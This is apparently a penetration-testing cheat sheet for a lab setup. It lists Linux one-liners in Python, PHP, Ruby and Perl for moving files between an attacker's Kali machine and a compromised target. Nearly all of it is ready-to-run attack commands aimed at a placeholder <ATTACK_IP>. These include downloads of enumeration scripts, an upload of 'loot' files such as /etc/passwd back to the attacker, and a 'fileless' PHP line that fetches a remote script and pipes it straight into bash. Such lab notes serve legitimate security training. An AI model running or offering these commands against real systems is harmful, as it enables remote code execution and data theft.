# Transferring Files with Code (Linux)

> **Quick Placeholder Guide (Change these values for your lab):**
> - `<ATTACK_IP>`: Your Kali VPN (`tun0`) IP address (e.g., `10.10.14.2`).
> - `<PORT>`: Your Kali web/upload server port (e.g., `8000`).
> - `<REMOTE_FILE>`: Name of the file hosted on your Kali machine (e.g., `LinEnum.sh`).
> - `<LOCAL_FILE>`: File path or output name on the target Linux machine (e.g., `/etc/passwd` or `LinEnum.sh`).

---
## 0. Pre-Check: Find Installed Languages on Target
**How to Use:** Run this command on the target Linux machine first when `wget` or `curl` is missing or blocked, so you know which language one-liner to use:

~~~bash
which python3 python php ruby perl
~~~

---

## 1. Python (Download & Upload)

### Python 3 — Download File (Kali to Target)
**How to Use:** Run this one-liner on the target Linux machine when `wget` or `curl` is missing or blocked, and Python 3 is installed.

~~~bash
python3 -c 'import urllib.request;urllib.request.urlretrieve("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>")'
~~~

### Python 2.7 — Download File (Kali to Target)
**How to Use:** Use this version on older Linux targets that only have Python 2.7 installed.

~~~bash
python2.7 -c 'import urllib;urllib.urlretrieve("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>")'
~~~

### Python 3 — Upload File (Target to Kali)
**How to Use:** First start the Python upload server on your Kali machine, then run the `requests.post` one-liner on the target machine to send loot files back to Kali.

**Step 1 — Kali (Start Upload Server):**
~~~bash
python3 -m uploadserver
~~~

**Step 2 — Target Linux (Send File to Kali):**
~~~bash
python3 -c 'import requests;requests.post("http://<ATTACK_IP>:8000/upload",files={"files":open("<LOCAL_FILE>","rb")})'
~~~

---

## 2. PHP (Download & Fileless Execution)

### PHP `file_get_contents()` — Download File to Disk
**How to Use:** Run this on web servers where PHP CLI is installed to download a file and save it locally.

~~~bash
php -r '$file = file_get_contents("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>"); file_put_contents("<LOCAL_FILE>",$file);'
~~~

### PHP `fopen()` — Download File in Chunks
**How to Use:** Alternative PHP method that reads and writes the file in small 1024-byte blocks (useful for larger files).

~~~bash
php -r 'const BUFFER = 1024; $fremote = fopen("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "rb"); $flocal = fopen("<LOCAL_FILE>", "wb"); while ($buffer = fread($fremote, BUFFER)) { fwrite($flocal, $buffer); } fclose($flocal); fclose($fremote);'
~~~

### PHP Fileless Execution (Pipe Directly to Bash)
**How to Use:** Downloads a script from Kali and executes it directly in memory without saving any file to the target disk.

~~~bash
php -r '$lines = @file("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>"); foreach ($lines as $line_num => $line) { echo $line; }' | bash
~~~

---

## 3. Ruby & Perl (One-Liner Downloads)

### Ruby — Download File
**How to Use:** Run this one-liner if Ruby is installed on the target Linux host.

~~~bash
ruby -e 'require "net/http"; File.write("<LOCAL_FILE>", Net::HTTP.get(URI.parse("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>")))'
~~~

### Perl — Download File
**How to Use:** Run this one-liner if Perl and the `LWP::Simple` module are available on the target Linux host.

~~~bash
perl -e 'use LWP::Simple; getstore("http://<ATTACK_IP>:<PORT>/<REMOTE_FILE>", "<LOCAL_FILE>");'
~~~
